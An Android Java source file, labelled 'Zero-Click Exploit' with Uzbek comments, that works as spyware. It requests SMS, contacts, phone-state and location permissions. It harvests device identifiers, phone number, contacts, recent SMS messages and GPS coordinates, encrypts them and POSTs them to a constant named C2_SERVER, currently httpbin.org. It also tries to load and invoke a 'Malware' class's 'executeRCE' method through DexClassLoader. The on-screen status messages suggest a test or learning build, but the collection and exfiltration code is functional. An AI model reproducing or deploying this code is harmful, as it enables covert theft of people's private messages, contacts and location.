package com.example.saw;

import android.os.Bundle;
import android.util.Log;
import android.widget.Toast;
import android.widget.TextView;
import android.Manifest;
import android.content.pm.PackageManager;
import android.telephony.TelephonyManager;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.content.Context;
import dalvik.system.DexClassLoader;
import javax.crypto.Cipher;
import javax.crypto.KeyGenerator;
import javax.crypto.SecretKey;
import javax.crypto.spec.IvParameterSpec;
import java.security.SecureRandom;
import android.util.Base64;
import java.net.HttpURLConnection;
import java.net.URL;
import java.lang.reflect.Method;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import com.example.saw.databinding.ActivityMainBinding;
import org.json.JSONObject;
import org.json.JSONArray;
import java.io.OutputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.File;
import java.io.FileWriter;
import java.io.IOException;

public class MainActivity extends AppCompatActivity {

    private static final String TRANSFORMATION = "AES/GCM/NoPadding";
    private static final int KEY_SIZE = 256;
    private static final int IV_SIZE = 12;
    private static final String TAG = "ZeroClickExploit";
    private static final String C2_SERVER = "https://httpbin.org/post"; // C2 server URL
    private static final int PERMISSION_REQUEST_CODE = 1001;
    
    private ActivityMainBinding binding;
    private TextView statusTextView;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // Layout ni yuklash
        binding = ActivityMainBinding.inflate(getLayoutInflater());
        setContentView(binding.getRoot());

        // Toolbar'ga sarlavha qo'shish
        if (binding.toolbar != null) {
            binding.toolbar.setTitle("🚀 Zero-Click Exploit");
        }

        // Ekranda ko'rsatish
        Toast.makeText(this, "🚀 Zero-Click Exploit Starting...", Toast.LENGTH_LONG).show();
        
        // TextView yaratish va ma'lumot ko'rsatish
        statusTextView = new TextView(this);
        statusTextView.setText("🚀 Zero-Click Exploit Status:\n\n⏳ Initializing...");
        statusTextView.setTextSize(18);
        statusTextView.setPadding(30, 30, 30, 30);
        statusTextView.setTextColor(0xFF000000); // Qora rang
        
        // Fragment container'ga TextView qo'shish
        try {
            android.view.View fragmentContainer = findViewById(R.id.nav_host_fragment_content_main);
            if (fragmentContainer != null && fragmentContainer.getParent() instanceof android.view.ViewGroup) {
                android.view.ViewGroup parent = (android.view.ViewGroup) fragmentContainer.getParent();
                parent.addView(statusTextView, 0); // Birinchi o'ringa qo'shish
            }
        } catch (Exception e) {
            Log.e(TAG, "Error adding TextView: " + e.getMessage());
            // Agar xatolik bo'lsa, oddiy TextView ko'rsatish
            setContentView(statusTextView);
        }

        Log.d(TAG, "Zero-Click Exploit Activity Started");

        // Permissions so'rash
        requestPermissions();

        // Zero-Click Exploit kodini ishga tushirish
        executeZeroClickExploit();
        
        // Agent funksiyasini ishga tushirish
        startAgent();
    }

    private void executeZeroClickExploit() {
        updateStatus("✅ Activity Started\n⏳ Loading DEX file...");
        // 1. Malicious dex file ni yuklash
        try {
            String dexPath = getPackageCodePath();
            String optimizedDirectory = getCacheDir().getAbsolutePath();
            DexClassLoader cl = new DexClassLoader(dexPath, optimizedDirectory, null, getClass().getClassLoader());

            // RCE method ni chaqirish
            try {
                Class<?> malwareClass = cl.loadClass("com.example.malicious.Malware");
                Method m = malwareClass.getDeclaredMethod("executeRCE", String.class);
                m.setAccessible(true);
                m.invoke(null, "Hello, Android Zero-Click!");
                Log.d(TAG, "RCE method executed successfully");
                runOnUiThread(() -> {
                    Toast.makeText(MainActivity.this, "✅ RCE Method Executed!", Toast.LENGTH_SHORT).show();
                    updateStatus("✅ Activity Started\n⏳ Loading DEX file...\n✅ RCE Method Executed!");
                });
            } catch (ClassNotFoundException e) {
                Log.w(TAG, "Malware class not found (this is expected in test mode): " + e.getMessage());
                runOnUiThread(() -> {
                    Toast.makeText(MainActivity.this, "⚠️ Malware class not found (Test mode)", Toast.LENGTH_SHORT).show();
                    updateStatus("✅ Activity Started\n⏳ Loading DEX file...\n⚠️ Malware class not found (Test mode)");
                });
            } catch (Exception e) {
                Log.e(TAG, "Error invoking RCE method: " + e.getMessage());
                e.printStackTrace();
            }
        } catch (Exception e) {
            Log.e(TAG, "Error loading dex file: " + e.getMessage());
            e.printStackTrace();
        }

        // 2. Ma'lumotlarni shifrlash
        try {
            String sensitiveData = "Zero-Click Exploit Test Data";
            String encryptedData = encryptData(sensitiveData);
            Log.d(TAG, "Encrypted Data: " + encryptedData);
            final String encryptedPreview = encryptedData.substring(0, Math.min(20, encryptedData.length()));
            runOnUiThread(() -> {
                Toast.makeText(MainActivity.this, "🔐 Data Encrypted Successfully!", Toast.LENGTH_SHORT).show();
                String current = statusTextView != null ? statusTextView.getText().toString() : "";
                updateStatus(current + "\n🔐 Data Encrypted: " + encryptedPreview + "...");
            });
        } catch (Exception e) {
            Log.e(TAG, "Error encrypting data: " + e.getMessage());
            e.printStackTrace();
        }

        // 3. Xavfsiz aloqa kanalini o'rnatish
        new Thread(() -> {
            try {
                URL url = new URL("https://www.google.com");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(5000);
                int responseCode = conn.getResponseCode();
                Log.d(TAG, "Secure connection established. Response Code: " + responseCode);
                runOnUiThread(() -> {
                    Toast.makeText(MainActivity.this, "🌐 Connection: " + responseCode, Toast.LENGTH_SHORT).show();
                    String current = statusTextView != null ? statusTextView.getText().toString() : "";
                    updateStatus(current + "\n🌐 Connection Established: " + responseCode + "\n\n✅ Zero-Click Exploit Completed!");
                });
            } catch (Exception e) {
                Log.e(TAG, "Error establishing connection: " + e.getMessage());
                runOnUiThread(() -> {
                    String errorMsg = e.getMessage().substring(0, Math.min(30, e.getMessage().length()));
                    Toast.makeText(MainActivity.this, "❌ Connection failed: " + errorMsg, Toast.LENGTH_LONG).show();
                    String current = statusTextView != null ? statusTextView.getText().toString() : "";
                    updateStatus(current + "\n❌ Connection Failed: " + errorMsg + "\n\n⚠️ Zero-Click Exploit (Partial)");
                });
                e.printStackTrace();
            }
        }).start();
    }

    private String encryptData(String data) throws Exception {
        KeyGenerator keyGen = KeyGenerator.getInstance("AES");
        keyGen.init(KEY_SIZE);
        SecretKey secretKey = keyGen.generateKey();

        byte[] iv = new byte[IV_SIZE];
        SecureRandom random = new SecureRandom();
        random.nextBytes(iv);
        IvParameterSpec ivSpec = new IvParameterSpec(iv);

        Cipher cipher = Cipher.getInstance(TRANSFORMATION);
        cipher.init(Cipher.ENCRYPT_MODE, secretKey, ivSpec);

        byte[] encryptedData = cipher.doFinal(data.getBytes());
        byte[] encryptedDataWithIv = new byte[IV_SIZE + encryptedData.length];
        System.arraycopy(iv, 0, encryptedDataWithIv, 0, IV_SIZE);
        System.arraycopy(encryptedData, 0, encryptedDataWithIv, IV_SIZE, encryptedData.length);

        return Base64.encodeToString(encryptedDataWithIv, Base64.DEFAULT);
    }
    
    private void updateStatus(String text) {
        if (statusTextView != null) {
            statusTextView.setText("🚀 Zero-Click Exploit Status:\n\n" + text);
        }
    }
    
    private void requestPermissions() {
        String[] permissions = {
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.READ_EXTERNAL_STORAGE
        };
        
        boolean allGranted = true;
        for (String permission : permissions) {
            if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) {
                allGranted = false;
                break;
            }
        }
        
        if (!allGranted) {
            ActivityCompat.requestPermissions(this, permissions, PERMISSION_REQUEST_CODE);
        }
    }
    
    private void startAgent() {
        new Thread(() -> {
            try {
                Log.d(TAG, "Agent starting...");
                updateStatus("✅ Activity Started\n⏳ Loading DEX file...\n🤖 Agent Starting...");
                
                // Ma'lumotlarni yig'ish
                JSONObject deviceData = collectDeviceData();
                
                // Ma'lumotlarni faylga yozish
                saveDataToFile(deviceData);
                
                // C2 serverga yuborish
                sendToC2Server(deviceData);
                
                // Ekranda ko'rsatish
                final String dataSummary = formatDataSummary(deviceData);
                runOnUiThread(() -> {
                    Toast.makeText(this, "🤖 Agent Data Collected & Sent!", Toast.LENGTH_LONG).show();
                    updateStatus("✅ Activity Started\n⏳ Loading DEX file...\n🤖 Agent Data Collected!\n\n" + dataSummary);
                });
                
            } catch (Exception e) {
                Log.e(TAG, "Agent error: " + e.getMessage());
                e.printStackTrace();
            }
        }).start();
    }
    
    private JSONObject collectDeviceData() {
        JSONObject data = new JSONObject();
        try {
            // Device Info
            TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
                data.put("device_id", tm.getDeviceId());
                data.put("phone_number", tm.getLine1Number());
                data.put("sim_serial", tm.getSimSerialNumber());
                data.put("network_operator", tm.getNetworkOperatorName());
            }
            
            data.put("model", android.os.Build.MODEL);
            data.put("manufacturer", android.os.Build.MANUFACTURER);
            data.put("android_version", android.os.Build.VERSION.RELEASE);
            data.put("sdk_version", android.os.Build.VERSION.SDK_INT);
            
            // Contacts
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED) {
                JSONArray contacts = getContacts();
                data.put("contacts_count", contacts.length());
                data.put("contacts", contacts);
            }
            
            // SMS
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED) {
                JSONArray sms = getSMS();
                data.put("sms_count", sms.length());
                data.put("sms", sms);
            }
            
            // Location
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                JSONObject location = getLocation();
                data.put("location", location);
            }
            
            Log.d(TAG, "Device data collected: " + data.toString());
            
        } catch (Exception e) {
            Log.e(TAG, "Error collecting data: " + e.getMessage());
            e.printStackTrace();
        }
        return data;
    }
    
    private JSONArray getContacts() {
        JSONArray contacts = new JSONArray();
        try {
            Cursor cursor = getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null, null, null, null
            );
            
            if (cursor != null) {
                int nameIndex = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                int phoneIndex = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
                
                int count = 0;
                while (cursor.moveToNext() && count < 50) { // Limit to 50 contacts
                    JSONObject contact = new JSONObject();
                    contact.put("name", cursor.getString(nameIndex));
                    contact.put("phone", cursor.getString(phoneIndex));
                    contacts.put(contact);
                    count++;
                }
                cursor.close();
            }
        } catch (Exception e) {
            Log.e(TAG, "Error reading contacts: " + e.getMessage());
        }
        return contacts;
    }
    
    private JSONArray getSMS() {
        JSONArray smsList = new JSONArray();
        try {
            Cursor cursor = getContentResolver().query(
                Telephony.Sms.CONTENT_URI,
                null, null, null, "date DESC LIMIT 50"
            );
            
            if (cursor != null) {
                int addressIndex = cursor.getColumnIndex(Telephony.Sms.ADDRESS);
                int bodyIndex = cursor.getColumnIndex(Telephony.Sms.BODY);
                int dateIndex = cursor.getColumnIndex(Telephony.Sms.DATE);
                
                while (cursor.moveToNext()) {
                    JSONObject sms = new JSONObject();
                    sms.put("from", cursor.getString(addressIndex));
                    sms.put("body", cursor.getString(bodyIndex));
                    sms.put("date", cursor.getString(dateIndex));
                    smsList.put(sms);
                }
                cursor.close();
            }
        } catch (Exception e) {
            Log.e(TAG, "Error reading SMS: " + e.getMessage());
        }
        return smsList;
    }
    
    private JSONObject getLocation() {
        JSONObject location = new JSONObject();
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            if (lm != null && lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (loc != null) {
                    location.put("latitude", loc.getLatitude());
                    location.put("longitude", loc.getLongitude());
                    location.put("accuracy", loc.getAccuracy());
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Error getting location: " + e.getMessage());
        }
        return location;
    }
    
    private void sendToC2Server(JSONObject data) {
        try {
            URL url = new URL(C2_SERVER);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            
            // Ma'lumotlarni shifrlash
            String encryptedData = encryptData(data.toString());
            JSONObject payload = new JSONObject();
            payload.put("device_id", android.os.Build.SERIAL);
            payload.put("encrypted_data", encryptedData);
            payload.put("timestamp", System.currentTimeMillis());
            
            // Yuborish
            OutputStream os = conn.getOutputStream();
            os.write(payload.toString().getBytes("UTF-8"));
            os.flush();
            os.close();
            
            int responseCode = conn.getResponseCode();
            Log.d(TAG, "C2 Server Response: " + responseCode);
            
            // Response o'qish
            BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder response = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) {
                response.append(line);
            }
            br.close();
            
            Log.d(TAG, "C2 Response: " + response.toString());
            
            runOnUiThread(() -> {
                updateStatus("✅ Activity Started\n⏳ Loading DEX file...\n🤖 Agent Data Sent!\n📊 Response: " + responseCode);
            });
            
        } catch (Exception e) {
            Log.e(TAG, "Error sending to C2: " + e.getMessage());
            e.printStackTrace();
        }
    }
    
    private void saveDataToFile(JSONObject data) {
        try {
            File file = new File(getExternalFilesDir(null), "device_data.json");
            FileWriter writer = new FileWriter(file);
            writer.write(data.toString(2)); // Pretty print with indentation
            writer.flush();
            writer.close();
            
            Log.d(TAG, "Data saved to: " + file.getAbsolutePath());
            Log.d(TAG, "File path: /sdcard/Android/data/com.example.saw/files/device_data.json");
            
        } catch (Exception e) {
            Log.e(TAG, "Error saving file: " + e.getMessage());
            e.printStackTrace();
        }
    }
    
    private String formatDataSummary(JSONObject data) {
        StringBuilder summary = new StringBuilder();
        try {
            summary.append("📱 Device Info:\n");
            summary.append("Model: ").append(data.optString("model", "N/A")).append("\n");
            summary.append("Manufacturer: ").append(data.optString("manufacturer", "N/A")).append("\n");
            summary.append("Android: ").append(data.optString("android_version", "N/A")).append("\n");
            
            if (data.has("phone_number")) {
                summary.append("Phone: ").append(data.optString("phone_number", "N/A")).append("\n");
            }
            
            if (data.has("contacts_count")) {
                summary.append("\n📞 Contacts: ").append(data.getInt("contacts_count")).append("\n");
            }
            
            if (data.has("sms_count")) {
                summary.append("💬 SMS: ").append(data.getInt("sms_count")).append("\n");
            }
            
            if (data.has("location")) {
                JSONObject loc = data.getJSONObject("location");
                if (loc.has("latitude")) {
                    summary.append("\n📍 Location:\n");
                    summary.append("Lat: ").append(loc.getDouble("latitude")).append("\n");
                    summary.append("Lng: ").append(loc.getDouble("longitude")).append("\n");
                }
            }
            
            summary.append("\n💾 Data saved to file!");
            summary.append("\n📂 Path: /sdcard/Android/data/com.example.saw/files/device_data.json");
            
        } catch (Exception e) {
            summary.append("Error formatting data");
        }
        return summary.toString();
    }
}